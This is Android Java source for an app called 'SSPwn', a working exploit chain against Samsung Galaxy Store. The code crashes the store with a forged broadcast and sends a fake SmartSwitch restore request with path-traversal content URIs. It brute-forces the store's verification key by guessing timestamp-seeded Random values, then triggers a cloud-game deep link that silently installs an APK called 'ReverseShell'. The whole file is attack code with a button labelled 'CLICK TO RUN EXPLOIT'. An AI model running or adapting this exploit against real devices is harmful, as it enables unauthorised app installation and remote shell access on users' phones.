package com.example.sspwn;

import static android.content.Intent.FLAG_ACTIVITY_CLEAR_TOP;
import static android.content.Intent.FLAG_ACTIVITY_NEW_TASK;

import android.app.Activity;
import android.content.ComponentName;
import android.content.Intent;
import android.content.ServiceConnection;
import android.net.Uri;
import android.os.Bundle;
import android.os.IBinder;
import android.util.Log;
import android.view.Gravity;
import android.widget.Button;
import android.widget.ImageView;
import android.widget.LinearLayout;
import android.widget.TextView;
import android.widget.Toast;

import java.util.ArrayList;
import java.util.List;
import java.util.Random;
import java.util.concurrent.CountDownLatch;

public class MainActivity extends Activity {
    private static final String TAG = "SSPwn";

    public static final String APK_NAME = "samsungapps-000007222229-127755-1.apk";
    public static boolean restoreProcessStarted = false;

    // Configurable
    private static final long SLEEP_BEFORE_LOOP_MS = 300; // 1-2s wait
    private static final long ITER_PER_SEED = 20; // small delay between sends

    // Actions / extras / component
    private static final String ACTION_REQUEST_RESTORE =
            "com.samsung.android.intent.action.REQUEST_RESTORE_GALAXYSTORE";
    private static final String ACTION_RESPONSE_VERIFY =
            "com.samsung.android.intent.action.RESPONSE_VERIFY_GALAXYSTORE";
    private static final String CATEGORY_DEFAULT = Intent.CATEGORY_DEFAULT;
    private static final String EXTRA_VERIFY_KEY = "VERIFY_KEY";
    private static final String EXTRA_SOURCE = "SOURCE";
    private static final ComponentName SMARTSWITCH_COMPONENT =
            new ComponentName("com.sec.android.app.samsungapps",
                    "com.sec.android.app.samsungapps.smartswitch.SmartSwitchReceiver");
    private Thread runningThread = null;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        // Root layout: vertically centered and horizontally centered
        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setGravity(Gravity.CENTER); // <-- centers children both vertically and horizontally
        root.setPadding(40, 40, 40, 40);

        // Logo at the top
        ImageView logo = new ImageView(this);
        logo.setImageResource(R.drawable.logo); // put your logo in res/drawable
        LinearLayout.LayoutParams logoParams = new LinearLayout.LayoutParams(
                400,
                400
        );
        logoParams.bottomMargin = 60;
        logo.setLayoutParams(logoParams);

        // Text block
        TextView header = new TextView(this);
        header.setText("Click to start the exploit, and wait for the game to load.\nOnce it's loaded, go back to your homescreen.\nA new app \"ReverseShell\" should've been installed.");
        header.setTextSize(16);
        header.setGravity(Gravity.CENTER); // center text left-right
        header.setPadding(0, 0, 0, 50);

        // Bigger button
        Button startButton = new Button(this);
        startButton.setText("CLICK TO RUN EXPLOIT");
        startButton.setTextSize(20);
        startButton.setPadding(60, 40, 60, 40);

        startButton.setOnClickListener(v -> {
            if (runningThread != null) {
                runningThread.interrupt();
            }
            runningThread = new Thread(MainActivity.this::startExploit);
            runningThread.start();
            runOnUiThread(() -> Toast.makeText(MainActivity.this, "Exploit started, please wait.", Toast.LENGTH_SHORT).show());

        });

        // Add to layout
        root.addView(logo);
        root.addView(header);
        root.addView(startButton);

        setContentView(root);
    }

    /**
     * This function triggers the galaxy store DoS and forces it to crash
     */
    private void killGalaxyStore() {
        Intent intent = new Intent();
        intent.setAction("killdatshit");
        intent.setComponent(new ComponentName(
                "com.sec.android.app.samsungapps",
                "com.samsung.android.iap.receiver.IapReceiver"));
        sendBroadcast(intent);
        Log.w(TAG, "Sent crashing broadcast");
    }

    /**
     * Entry point for the exploit
     */
    private void startExploit() {
        try {
            // Force crashing the store:
            killGalaxyStore();
            restoreProcessStarted = false;

            Thread.sleep(SLEEP_BEFORE_LOOP_MS);

            // Prepare the restore data intent:
            Intent req = new Intent(ACTION_REQUEST_RESTORE);
            req.addCategory(CATEGORY_DEFAULT);
            req.putExtra(EXTRA_SOURCE, "SmartSwitch");

            // The URIs mimics DocumentProviders URIs, so the isDocumentURI() checks in Galaxy Store pass
            Uri rootUri = Uri.parse("content://com.example.sspwn.OpenContentProvider/document/root");
            Uri fileUri = Uri.parse("content://com.example.sspwn.OpenContentProvider/document/root%2F..%2F" + APK_NAME);
            req.putStringArrayListExtra("SAVE_PATH_URIS", new ArrayList<>(List.of(
                    rootUri.toString(),
                    fileUri.toString()
            )));

            req.setComponent(SMARTSWITCH_COMPONENT);

            /*
             * Restart Galaxy Store
             *
             * We use a service here to launch the Store in the background. This allows keeping our
             * app in foreground and avoids having to launch the game from the background, which can
             * be blocked by Android sometimes.
             */
            Intent serviceIntent = new Intent("com.sec.android.app.samsungapps.downloadservice.SamsungAppsDownloadService");
            serviceIntent.setPackage("com.sec.android.app.samsungapps");
            CountDownLatch latch = new CountDownLatch(1);

            // Save current time. This will be our first seed to try
            long seed = System.currentTimeMillis();

            ServiceConnection serviceConn = new ServiceConnection() {
                @Override
                public void onServiceConnected(ComponentName name, IBinder service) {
                    Log.i(TAG, "Store service is bound, start auth bruteforce");

                    // Release main thread
                    latch.countDown();
                }

                @Override
                public void onServiceDisconnected(ComponentName name) {
                    Log.w(TAG, "Store service disconnectde");
                }
            };
            boolean bindSuccess = this.bindService(serviceIntent, serviceConn, BIND_AUTO_CREATE);

            Log.i(TAG, "Galaxy Store .bindService res=" + bindSuccess);

            if (!bindSuccess) {
                runOnUiThread(() -> Toast.makeText(MainActivity.this, "Couldn't open Galaxy Store, please retry.", Toast.LENGTH_SHORT).show());
                return;
            }

            latch.await();

            long initSeed = seed;
            Log.i(TAG, "Random seeded with System.currentTimeMillis() = " + seed);
            Random rnd = new Random(seed);
            sendBroadcast(req);
            Log.i(TAG, "Sent REQUEST_RESTORE broadcast to SmartSwitchReceiver: " + SMARTSWITCH_COMPONENT);

            // Loop and send RESPONSE_VERIFY broadcasts with VERIFY_KEY = rnd.nextInt()
            while (!restoreProcessStarted) {
                // For each see, try a few nextInt() as the Random object is used in other parts of the app
                for (int j = 0; j < ITER_PER_SEED && !restoreProcessStarted; j++) {
                    int val = rnd.nextInt();
                    Intent res = new Intent(ACTION_RESPONSE_VERIFY);

                    res.putExtra(EXTRA_VERIFY_KEY, val);

                    sendBroadcast(res);
                }

                // Move on to the next possible startup time
                rnd = new Random(++seed);
            }

            // Everything is sent, restore process should start
            long time = (seed - initSeed);
            Log.i(TAG, "Done sending RESPONSE_VERIFY broadcasts, covered " + time + "ms.");
            runOnUiThread(() -> Toast.makeText(MainActivity.this, "Store auth bypassed, launching game.", Toast.LENGTH_SHORT).show());

            // Start the cloud game to trigger the Shell APK install
            Intent intent = new Intent("android.intent.action.VIEW");
            intent.setData(Uri.parse("normalbetasamsungapps://cloudgame/play?content_id=000007222229&orientation=01&fromBridge=Y&directinstall=01&ua=01"));
            intent.setFlags(FLAG_ACTIVITY_NEW_TASK | FLAG_ACTIVITY_CLEAR_TOP);

            // Clean code always, avoid leaking service conn
            this.unbindService(serviceConn);

            startActivity(intent);
            runOnUiThread(() -> Toast.makeText(MainActivity.this, "Exploit done, you can quit game once it has loaded.", Toast.LENGTH_SHORT).show());
            finish();
        } catch (InterruptedException e) {
            Log.e(TAG, "Thread interrupted", e);
            Thread.currentThread().interrupt();
        } catch (Exception e) {
            Log.e(TAG, "Unexpected error in runTestSequence", e);
            runOnUiThread(() -> Toast.makeText(MainActivity.this, "Error: " + e.getMessage(), Toast.LENGTH_LONG).show());
        }

    }
}
